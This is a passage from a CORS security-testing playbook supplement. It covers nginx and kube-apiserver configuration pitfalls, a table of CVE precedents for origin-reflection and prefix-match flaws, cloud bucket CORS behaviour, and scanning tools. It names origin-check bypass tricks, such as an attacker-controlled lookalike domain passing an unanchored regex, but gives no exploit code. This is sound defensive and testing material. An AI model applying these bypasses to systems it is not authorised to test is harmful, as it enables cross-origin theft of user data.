  `add_header Access-Control-Allow-Origin $http_origin always;` beside
  the credentials header. Two doc facts shape testing: `add_header`
  applies by default only to 200/201/204/206/301/302/303/304/307/308
  (no `always` → error responses carry no ACAO — absence on a 4xx is
  not evidence of unshared), and `add_header` directives are inherited
  from the previous level *only if the current level defines none* — a
  `location` block with any `add_header` silently drops server-level
  CORS headers, so enumerate per-location.
- **kube-apiserver `--cors-allowed-origins`** — takes regexes with an
  explicit anchoring warning (`^`/`//` … `$`/`:`); an unanchored
  `example.com` admits `https://example.com.attacker.example` — the
  3.1 unanchored-regex row at infrastructure scale. Credentialed
  nuance: the API server authenticates via `Authorization` bearer
  tokens the attacker page cannot set, so the browser-read value is
  hardening-grade unless a cookie-auth proxy sits in front.

### 2.5 Verified precedent rows (extend the Supplement-1 instance list)

| CVE / GHSA | Product · gate | Mechanism (per advisory) |
|---|---|---|
| CVE-2025-53092 / GHSA-9329-mxxw-qwf8 | Strapi `<5.20.0` → 5.20.0 | Default: reflects `Origin` + `ACAC: true`, no allowlist (CVSS 7.5) |
| CVE-2024-41659 / GHSA-p4fx-qf2h-jpmj | memos `<0.21.0` → 0.21.0 | Arbitrary origin reflected with `ACAC: true` (GHSL-2024-034; CVSS v4 8.6) — note: 416**59**, not 41657 (the casdoor ID aggregators conflate) |
| CVE-2025-62523 / GHSA-pgfw-f4mp-5445 | PILOS `<4.8.0` → 4.8.0 | Reflection + `ACAC: true`, but the vendor's own advisory applies this playbook's 1.3 discount: Laravel session handling means requests are not cross-site-authenticated by default (CVSS 6.3) — the honest-impact precedent |
| CVE-2024-25124 / GHSA-fmg4-x8pw-hjhg | gofiber/fiber `<2.52.1` → 2.52.1 | Middleware permitted `*`+credentials; fix = startup panic (CVSS 9.4) |
| CVE-2024-41657 / GHSA-mchx-7j67-8mcf | casdoor (version range self-contradictory in the advisory; no patched version listed) | **Prefix-only** Origin check — `localhost.example.com` passes (GHSL-2024-035; CVSS v4 8.6): the 3.1 `startswith` row, not reflection |
| CVE-2024-6839 / GHSA-7rxf-gvfg-47g4 | flask-cors `<=5.0.1` → 6.0.0 | Path-regex ordering picks the less-restrictive per-path rule (CWE-41) |
| CVE-2024-6866 / GHSA-43qf-4rqw-9q2g | flask-cors `<=5.0.1` → 6.0.0 | Case-insensitive path matching exposes restricted paths (CWE-178) |

### 2.6 Cloud object-storage shapes (prose pointers)

- **S3** — bucket `CORSRule` entries (`AllowedOrigins`, `AllowedMethods`,
  `AllowedHeaders`, `ExposeHeaders`, `MaxAgeSeconds`); matching is exact
  except one `*` wildcard per string (`http://*.example.com` = every
  subdomain, including attacker-controllable ones). Impact is
  "any site reads the bucket's objects," not a cookie-credentialed
  read. The aws unit owns the ecosystem side.
- **GCS** — two sharp edges: the **JSON API always allows CORS and
  returns default CORS headers regardless of the bucket's `origin`
  configuration** (only the XML API endpoints enforce the allowlist —
  a locked-down config can mask a fully-open JSON endpoint), and GCS
  never returns `Access-Control-Allow-Credentials`, so the
  credentialed-read branch does not apply to buckets directly. The
  gcp unit owns the ecosystem side.

### 2.7 Tooling deltas (appendix)

- **CorsMe** (Shivangx01b, Go) — automates the 3.1 matcher table
  directly (reflection, prefix, suffix, unescaped dot, `null`,
  special-character tricks); same low-volume scoping as Corsy.
- **CORStest** (RUB-NDS, Python 2) — James-Kettle-research lineage;
  dated dependency caveats.
- **Maintenance status** — Corsy last pushed ~2022, CORScanner ~2021:
  known and acceptable (the class is stable); CorsMe is the more
  recent shape. Corser remains the proxy-integrated option.

### References (Supplement 2, added 2026-12-16)

- WICG Local Network Access explainer — https://github.com/WICG/local-network-access/blob/main/explainer.md
- Chrome for Developers, New permission prompt for Local Network Access — https://developer.chrome.com/blog/local-network-access
- Chrome 142 release notes — https://developer.chrome.com/release-notes/142
- WHATWG Fetch Standard (preflight cache keying, response tainting, origin serialization) — https://fetch.spec.whatwg.org/
- MDN, Cross-Origin-Embedder-Policy (cors-mode requests not blocked by COEP) — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Cross-Origin-Embedder-Policy
- web.dev, Protect your resources from web attacks with Fetch Metadata — https://web.dev/articles/fetch-metadata
- MDN, Fetch metadata request headers — https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Fetch_metadata
- MDN, Set-Cookie SameSite — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie/SameSite
- Chromium, Changes to Cross-Origin Requests in Extension Content Scripts — https://chromium.org/Home/chromium-security/extension-cors
- Chromium docs/idn.md (scheme-gated lookalike defense) — https://chromium.googlesource.com/chromium/src/+/main/docs/idn.md
- MDN, Access-Control-Max-Age (browser caps) — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Access-Control-Max-Age
- MDN, Access-Control-Expose-Headers — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Access-Control-Expose-Headers
- RustSec RUSTSEC-2024-0421 / CVE-2024-12224, idna punycode comparison — https://rustsec.org/advisories/RUSTSEC-2024-0421.html
- AWS S3, Elements of a CORS configuration — https://docs.aws.amazon.com/AmazonS3/latest/userguide/cors-configuration.html
- Google Cloud Storage, Configuring CORS — https://cloud.google.com/storage/docs/configuring-cors
- Spring Framework javadoc, CorsConfiguration (validateAllowCredentials, allowedOriginPatterns) — https://docs.spring.io/spring-framework/docs/current/javadoc-api/org/springframework/web/cors/CorsConfiguration.html
- Microsoft Learn, Enable CORS in ASP.NET Core (SetIsOriginAllowed warning, UseCors ordering) — https://learn.microsoft.com/en-us/aspnet/core/security/cors
- nginx, ngx_http_headers_module (add_header status codes, inheritance) — https://nginx.org/en/docs/http/ngx_http_headers_module.html
- Kubernetes kube-apiserver reference (--cors-allowed-origins anchoring) — https://kubernetes.io/docs/reference/command-line-tools-reference/kube-apiserver/
- GHSA-9329-mxxw-qwf8, GHSA-p4fx-qf2h-jpmj, GHSA-pgfw-f4mp-5445, GHSA-fmg4-x8pw-hjhg, GHSA-mchx-7j67-8mcf, GHSA-7rxf-gvfg-47g4, GHSA-43qf-4rqw-9q2g — github.com/advisories
- CorsMe — https://github.com/Shivangx01b/CorsMe · CORStest — https://github.com/RUB-NDS/CORStest

*Supplement added 2026-12-16: PNA→LNA supersession with the Chrome-142 permission model, ORB/COOP/COEP non-mitigation and Fetch-Metadata coexistence, the Chrome-centric credentialed-read note; matcher rows for extension origins, redirect-taint null, IDN/punycode (CVE-2024-12224), scheme/port tuple with the WS hand-rolled-allowlist surface, and the resource-matcher (path) axis (flask-cors CVE-2024-6839/6866); the preflight-side envelope (Max-Age caps and the stale-permission window, Allow-Headers/Methods reflection with the OPTIONS and Authorization over-claims killed, Expose-Headers as the leak channel); framework guards (Spring/ASP.NET/fiber) with their named evasions (allowedOriginPatterns breadth, SetIsOriginAllowed, nginx add_header mechanics, kube-apiserver anchoring); seven mechanism-verified precedent rows; S3/GCS bucket shapes; CorsMe/CORStest — merged from three dispatched deep-research reports (claude-opus-4-8), every claim primary-source-verified at write time; unverified leads refused. Two myths corrected in passing: cross-origin preflight-cache poisoning and OPTIONS auth bypass. Extends 1.3, 2.4, 3.1, Phases 2–3, 4.3, and the appendix; no existing content altered beyond the frontmatter version/source/provenance bump.*
